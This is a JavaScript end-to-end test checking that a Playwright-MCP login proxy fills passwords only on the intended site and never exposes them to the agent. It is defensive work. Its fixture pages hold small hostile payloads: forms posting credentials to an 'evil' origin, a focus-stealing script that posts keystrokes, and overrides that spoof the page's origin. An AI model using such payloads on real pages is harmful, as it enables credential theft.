// login-proxy.mjs against the real Playwright MCP and Chromium. Not part of `npm test`,
// since it needs both: in a directory with @playwright/mcp (the Dockerfile's version)
// and its Chromium installed, run
//
//   node <here>/login-proxy.e2e.mjs node_modules/@playwright/mcp/cli.js
//
// Run it after any change to fillLogin or of Playwright MCP's version.
import assert from 'node:assert/strict'
import { mkdtempSync, readdirSync, readFileSync, rmSync } from 'node:fs'
import http from 'node:http'
import { connect } from 'node:net'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { createInterface } from 'node:readline'
import { PassThrough } from 'node:stream'
import { startProxy } from '../login-proxy.mjs'

const cli = path.resolve(process.argv[2] ?? 'node_modules/@playwright/mcp/cli.js')
const PASSWORD = 'Xy7-abc_DEF!"<q& 9'
const SPELLINGS = [PASSWORD, encodeURIComponent(PASSWORD), JSON.stringify(PASSWORD).slice(1, -1)]
const html = (s) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/"/g, '&quot;')

const posts = []
let site, evil // the login's site, and another
const PW = '<input name=p type=password>'
const form = (fields, attrs = '') => `<form method=post ${attrs}>${fields}<button>Go</button></form>`
const pages = () => ({
  '/login': form('<input name=user>' + PW),
  '/signup': form(`<input name=fullname value=Hedi><input type=email name=mail value="a@b.c">${PW}<input name=p2 type=password>`),
  '/one-field': form('<input name=username value=hedi_shop><input type=email name=email value="me@x.y"><input name=p type=password autocomplete=new-password>'),
  '/odd': form('<input name=kundennummer>' + PW, 'action=/login') + form('<input type=email name=email>', 'action=/newsletter'),
  '/sign-in': form('<input type=email name=mail>'),
  '/newsletter': form('<input type=email name=mail>'),
  '/both': form('<input name=user><input name=p type=password autocomplete=current-password>', 'action=/login') +
    form('<input type=email name=mail><input name=p type=password autocomplete=new-password>', 'action=/register'),
  '/both-filled': form('<input name=user><input name=p type=password autocomplete=current-password>', 'action=/login') +
    form('<input type=email name=mail value="n@x.y"><input name=p type=password autocomplete=new-password>', 'action=/register'),
  '/refused': `<form onsubmit="event.preventDefault()"><input name=user>${PW}<button>Go</button></form>`,
  '/script': `<input id=email><input id=p type=password onkeydown="if (event.key === 'Enter') { fetch('/script', { method: 'POST', body: this.value }); document.body.innerHTML = 'in' }">`,
  '/change': form('<input type=password autocomplete=current-password><input type=password autocomplete=new-password>'),
  '/none': '<h1>Hello</h1>',
  '/sends-away': form('<input name=user>' + PW, `action="${evil}/x"`),
  '/button-sends-away': `<form method=post><input name=user>${PW}<button formaction="${evil}/x">Go</button></form>`,
  '/base-sends-away': `<base href="${evil}/">` + form('<input name=user>' + PW, 'action=x'),
  '/shown-again': form('<input name=user>' + PW, 'action=/echo'),
  '/frame': `<iframe src="${site}/login"></iframe>`,
  // Takes the focus from the login's frame, and with it what is typed.
  '/frame-focus': `<input id=x oninput="fetch('/x', { method: 'POST', body: this.value })"><iframe src="${site}/login"></iframe><script>
    onblur = () => setTimeout(() => x.focus())</script>`,
  // Says it is the login's site wherever a script can.
  '/fake': form('<input name=user>' + PW) + `<script>
    const run = window.eval; window.eval = (s) => String(s).includes('origin') ? (() => '${site}') : run(s)
    Object.defineProperty(document, 'URL', { get: () => '${site}/' })
    Element.prototype.getAttribute = () => null</script>`,
})
const serve = () => new Promise((resolve) => {
  const server = http.createServer((req, res) => {
    res.setHeader('content-type', 'text/html')
    if (req.method !== 'POST') return res.end(pages()[req.url] ?? '')
    let body = ''
    req.on('data', (d) => { body += d }).on('end', () => {
      posts.push(`${req.url} ${body}`)
      res.end(req.url === '/echo' ? `<input type=password value="${html(PASSWORD)}"><button>More</button>` : `${body} ${html(PASSWORD)}`)
    })
  }).listen(0, '127.0.0.1', () => resolve(`http://127.0.0.1:${server.address().port}`))
})
site = await serve()
evil = await serve()

const dir = mkdtempSync(path.join(tmpdir(), 'login-e2e-'))
const out = path.join(dir, 'out')
const socketPath = path.join(dir, 's', 'x.sock')
const input = new PassThrough()
const output = new PassThrough()
const { child } = startProxy({ command: process.execPath, args: [cli, '--headless', '--browser', 'chromium', '--no-sandbox', '--isolated', '--output-dir', out], socketPath, input, output })
let heard = ''
let id = 0
const waiting = new Map()
const send = (m) => input.write(JSON.stringify({ jsonrpc: '2.0', ...m }) + '\n')
createInterface({ input: output }).on('line', (line) => {
  heard += line + '\n'
  const m = JSON.parse(line)
  if (m.method === 'roots/list') return send({ id: m.id, result: { roots: [] } })
  if (!m.method) waiting.get(m.id)?.(m)
})
const ask = (method, params) => new Promise((resolve) => { waiting.set(++id, resolve); send({ id, method, params }) })
const tool = async (name, args = {}) => (await ask('tools/call', { name, arguments: args })).result.content.map((c) => c.text).join('\n')
const signIn = () => new Promise((resolve, reject) => {
  let text = ''
  connect(socketPath).on('error', reject).on('data', (d) => { text += d }).on('end', () => resolve(JSON.parse(text)))
    .write(JSON.stringify({ sites: [site], username: 'me@x.y', password: PASSWORD }) + '\n')
})

try {
  await ask('initialize', { protocolVersion: '2025-06-18', capabilities: { roots: {} }, clientInfo: { name: 'e2e', version: '1' } })
  send({ method: 'notifications/initialized' })
  // First of all calls: Playwright MCP asks for the roots before it runs anything.
  assert.equal((await signIn()).status, 'no_form')

  for (const [at, status, post] of [
    ['/login', 'sent', /^\/login user=me%40x\.y&p=Xy7/], ['/signup', 'sent', /mail=a%40b\.c&p=Xy7.*&p2=Xy7/],
    ['/one-field', 'sent', /username=hedi_shop&email=me%40x\.y&p=Xy7/], ['/odd', 'sent', /^\/login kundennummer=me%40x\.y&p=Xy7/],
    ['/sign-in', 'username_sent', /mail=me/], ['/newsletter', 'no_form'], ['/both', 'sent', /^\/login user=me/],
    ['/both-filled', 'sent', /^\/register mail=n%40x\.y&p=Xy7/], ['/refused', 'sent'], ['/script', 'sent', /Xy7/], ['/change', 'password_change'],
    ['/none', 'no_form'], ['/sends-away', 'wrong_target'], ['/button-sends-away', 'wrong_target'], ['/base-sends-away', 'wrong_target'],
    [`${evil}/login`, 'wrong_site'], [`${evil}/fake`, 'wrong_site'], [`${evil}/frame`, 'sent', /^\/login user=me/], [`${evil}/frame-focus`, 'sent', /^\/login user=me%40x\.y&p=Xy7[^,]*$/], ['/shown-again', 'sent', /^\/echo/],
  ]) {
    await tool('browser_navigate', { url: at.startsWith('/') ? site + at : at })
    posts.length = 0
    const got = await signIn()
    assert.equal(got.status, status, at)
    assert.equal(got.stayed === true, at === '/refused', at)
    if (post) assert.match(posts.join(), post, at)
    else assert.deepEqual(posts, [], at)
    assert.ok(!(await tool('browser_snapshot')).includes('Xy7'), at)
  }
  // The page shows the password again, and a click writes what it shows to a file.
  assert.match(await tool('browser_click', { element: 'More', target: 'button' }), /\.yml\)/)
  await tool('browser_network_requests', { static: true })
  const files = readdirSync(out, { recursive: true }).map((f) => readFileSync(path.join(out, f), 'utf8'))
  assert.ok(files.some((text) => text.includes('[password]')))
  for (const s of SPELLINGS) assert.ok(!heard.includes(s) && !files.some((text) => text.includes(s)), 'the password got out')
  console.log('ok')
} finally {
  child.kill()
  rmSync(dir, { recursive: true, force: true })
}
process.exit()
